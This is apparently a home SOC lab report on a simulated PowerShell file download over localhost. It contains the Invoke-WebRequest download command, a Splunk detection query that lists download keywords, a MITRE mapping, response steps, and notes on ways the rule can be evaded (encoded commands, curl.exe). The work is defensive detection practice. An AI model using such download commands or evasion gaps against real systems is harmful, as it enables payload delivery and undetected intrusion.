# Investigation Report 02: PowerShell File Download

**Project:** Silent Breach (home SOC lab)
**Date of activity:** 24 December 2026 (local lab time)
**Host / user:** SOC-LAB-W11 / LabUser
**Activity type:** Authorised, locally generated simulation

## 1. Summary
A child PowerShell process used `Invoke-WebRequest` to download `update.txt` from a web server on the same machine (127.0.0.1:8080) into the Downloads folder. The file was a harmless text file and was not executed.

## 2. Scenario
This is stage 2 of the Silent Breach storyline: after running code, an intruder brings a file onto the machine. A Python `http.server` bound to localhost stood in for the attacker's server.

Command used:

```
powershell.exe -NoProfile -Command "Invoke-WebRequest -Uri http://127.0.0.1:8080/update.txt -OutFile $env:USERPROFILE\Downloads\update.txt -UseBasicParsing"
```

## 3. Timeline (representative run)
ProcessGuid: `{601125dd-cf98-6b2c-2331-010000006600}`

| Time | Source | Event | Detail |
|---|---|---|---|
| 13:24:00.275 | Sysmon ID 1 | Process created | powershell.exe with `Invoke-WebRequest`; parent powershell.exe |
| 13:24:00.519 | Sysmon ID 11 | File created | `__PSScriptPolicyTest_*.ps1` in Temp |
| 13:24:00.521 | Sysmon ID 11 | File created | `__PSScriptPolicyTest_*.psm1` in Temp |
| 13:24:01 | Web server log | Request served | `GET /update.txt` returned 200 |
| 13:24:01.179 | Sysmon ID 11 | File created | `%USERPROFILE%\Downloads\update.txt` |
| 13:24:01.319 | Sysmon ID 5 | Process ended | powershell.exe |

## 4. Analysis
- The command line shows the source URL and the destination path.
- The parent is an interactive PowerShell window, which matches how the test was launched.
- The two `__PSScriptPolicyTest_` files are normally created by PowerShell when it checks script execution policy. They are not the downloaded payload.
- **No Sysmon Event ID 3 (network connection) appears for this process**, although my config is meant to log connections from PowerShell. The connection is confirmed by the web server log instead. The cause has not been determined.
- The same command appears in 8 process creation events between 10:09 and 13:32. These were repeated test runs. The server log screenshot shows 5 successful requests.

## 5. Detection
Alert name: **SB - PowerShell File Download**

```
index=silent_breach EventID=1 (Image="*\\powershell.exe" OR Image="*\\pwsh.exe")
(CommandLine="*Invoke-WebRequest*" OR CommandLine="*iwr *" OR CommandLine="*DownloadString*" OR CommandLine="*DownloadFile*" OR CommandLine="*Start-BitsTransfer*")
| table _time host User ParentImage CommandLine ProcessGuid
```

Schedule: cron `*/5 * * * *`, triggers when results are greater than 0.

**Test result:** the search returned exactly one event for the 13:20 to 13:25 window, matching the 13:24 run.
**Alert firing:** not yet verified.

## 6. MITRE ATT&CK
| Technique | Name | Note |
|---|---|---|
| T1059.001 | PowerShell | Command execution |
| T1105 | Ingress Tool Transfer | Simulated over localhost |

## 7. Verdict
**True positive for the detection, benign activity.** The rule matched the behaviour it was written for, and the activity was my own authorised test.

## 8. Response if this were unplanned
1. Confirm with the user whether they ran the command.
2. Isolate the host if they did not.
3. Hash and analyse the downloaded file without running it.
4. Block the source address or domain.
5. Search for later execution of the file and for the same URL on other hosts.

## 9. Limitations
- Only command-line text is matched, so encoded commands, commands typed into an open PowerShell window, `curl.exe` and other download tools can be missed.
- Legitimate admin scripts that download files will also match.
- Localhost traffic does not reproduce a real external connection (no DNS lookup or remote IP reputation).

## 10. Next steps
- Find out why Event ID 3 was not recorded.
- Verify the alert in Triggered Alerts.
- Run a benign command (`Get-Date`) and confirm it does not match.

## 11. Evidence
![Server started](../evidence/sim2/S2-01_server_started.png)
![Download command](../evidence/sim2/S2-02_download_command.png)
![Server request log](../evidence/sim2/S2-03_server_request_log.png)
![Process creation events](../evidence/sim2/S2-04_process_creation.png)
![Process timeline](../evidence/sim2/S2-05_timeline.png)
![Detection result](../evidence/sim2/S2-06_detection_results.png)
![Alert configuration](../evidence/sim2/S2-07_alert_config.png)
